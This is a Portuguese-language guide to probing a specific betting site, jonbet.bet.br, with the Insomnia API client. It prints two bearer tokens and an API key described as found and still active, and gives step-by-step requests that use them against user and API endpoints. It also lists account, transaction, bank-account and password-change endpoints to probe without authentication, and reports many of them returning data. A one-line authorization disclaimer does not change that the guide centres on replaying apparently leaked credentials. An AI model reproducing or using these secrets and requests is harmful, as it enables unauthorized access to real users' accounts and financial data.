# Guia: Como Testar Vulnerabilidades no Insomnia

Este guia mostra como testar os endpoints e tokens encontrados no Insomnia.

## 📥 Importar Coleção

1. Abra o Insomnia
2. Clique em **Create** → **Import/Export** → **Import Data** → **From File**
3. Selecione o arquivo `insomnia_collection.json`
4. A coleção "Jonbet Security Tests" será importada com todas as requisições

## 🔑 Tokens Encontrados (ATIVOS)

### Token 1
```
33363295-f3f3-49aa-8d76-4308c16fd492
```

### Token 2
```
277fae81-c12a-4d80-9ff1-2b091774f582
```

### API Key
```
c9c53a1635a39074fe8c68b0316ea0c7
```

## 📋 Requisições Importantes

### 1. Testar Token no Endpoint /users/me

**Método:** GET  
**URL:** `https://jonbet.bet.br/users/me`  
**Headers:**
```
Authorization: Bearer 33363295-f3f3-49aa-8d76-4308c16fd492
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
```

**Como fazer manualmente:**
1. Crie uma nova requisição no Insomnia
2. Método: **GET**
3. URL: `https://jonbet.bet.br/users/me`
4. Vá na aba **Headers**
5. Adicione:
   - `Authorization`: `Bearer 33363295-f3f3-49aa-8d76-4308c16fd492`
   - `User-Agent`: `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36`
6. Clique em **Send**

### 2. Testar API Key

**Método:** GET  
**URL:** `https://jonbet.bet.br/api/?api_key=c9c53a1635a39074fe8c68b0316ea0c7`  
**OU no Header:**
```
X-API-Key: c9c53a1635a39074fe8c68b0316ea0c7
```

### 3. Testar Endpoints Sensíveis (sem autenticação)

Teste estes endpoints para verificar se estão protegidos:

- `GET https://jonbet.bet.br/account`
- `GET https://jonbet.bet.br/account/transactions`
- `GET https://jonbet.bet.br/users/bank-accounts`
- `GET https://jonbet.bet.br/users/change_password`
- `GET https://jonbet.bet.br/auth/refresh_token`

## 🎯 Passo a Passo Manual

### Criar Requisição para Testar Token

1. **Criar Nova Requisição:**
   - Clique em **New Request**
   - Nome: "Test Token 1"

2. **Configurar Método e URL:**
   - Método: **GET**
   - URL: `https://jonbet.bet.br/users/me`

3. **Adicionar Headers:**
   - Clique na aba **Headers**
   - Adicione:
     ```
     Authorization: Bearer 33363295-f3f3-49aa-8d76-4308c16fd492
     ```

4. **Enviar Requisição:**
   - Clique em **Send**
   - Verifique o status code (200 = token ativo!)

### Testar API Key

1. **Nova Requisição:**
   - Método: **GET**
   - URL: `https://jonbet.bet.br/api/`

2. **Adicionar API Key (duas formas):**

   **Forma 1 - Query Parameter:**
   - Aba **Query**
   - Adicione: `api_key` = `c9c53a1635a39074fe8c68b0316ea0c7`

   **Forma 2 - Header:**
   - Aba **Headers**
   - Adicione: `X-API-Key` = `c9c53a1635a39074fe8c68b0316ea0c7`

3. **Enviar e verificar resposta**

## 🔍 O que Observar nas Respostas

### Status Codes Importantes:
- **200 OK** - Endpoint acessível (pode ser vulnerável se não requerer auth)
- **401 Unauthorized** - Requer autenticação (bom sinal)
- **403 Forbidden** - Acesso negado (bom sinal)
- **404 Not Found** - Endpoint não existe
- **500 Internal Server Error** - Erro do servidor (possível vulnerabilidade)

### Respostas com Dados Sensíveis:
- Procure por: `password`, `secret`, `token`, `api_key`, `email`, `phone`
- Verifique se retorna dados de usuário sem autenticação
- Verifique se há informações de erro expostas

## 📝 Exemplos de Requisições

### Exemplo 1: Testar Token Ativo
```http
GET https://jonbet.bet.br/users/me
Authorization: Bearer 33363295-f3f3-49aa-8d76-4308c16fd492
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
```

### Exemplo 2: Testar API sem Autenticação
```http
GET https://jonbet.bet.br/api/
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
```

### Exemplo 3: Testar API com API Key
```http
GET https://jonbet.bet.br/api/?api_key=c9c53a1635a39074fe8c68b0316ea0c7
X-API-Key: c9c53a1635a39074fe8c68b0316ea0c7
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
```

## ⚠️ Avisos Importantes

1. **Use apenas em sistemas autorizados** - Testar sistemas sem permissão é ilegal
2. **Não compartilhe tokens** - Os tokens encontrados são sensíveis
3. **Documente os resultados** - Anote o que funciona e o que não funciona
4. **Teste com cuidado** - Não faça muitas requisições para não sobrecarregar o servidor

## 🎨 Dicas do Insomnia

- **Environments**: Crie um environment com variáveis para os tokens
- **Pre-request Scripts**: Use para gerar tokens dinamicamente
- **Response Filters**: Use para destacar dados sensíveis nas respostas
- **Tags**: Organize requisições por tipo de vulnerabilidade

## 📊 Resultados Esperados

Com base nos testes já realizados:

✅ **Tokens ATIVOS** - Retornam status 200  
✅ **Endpoints sensíveis** - Muitos retornam 200 (possível falta de autenticação)  
⚠️ **API Key** - Precisa ser testada para confirmar se está ativa

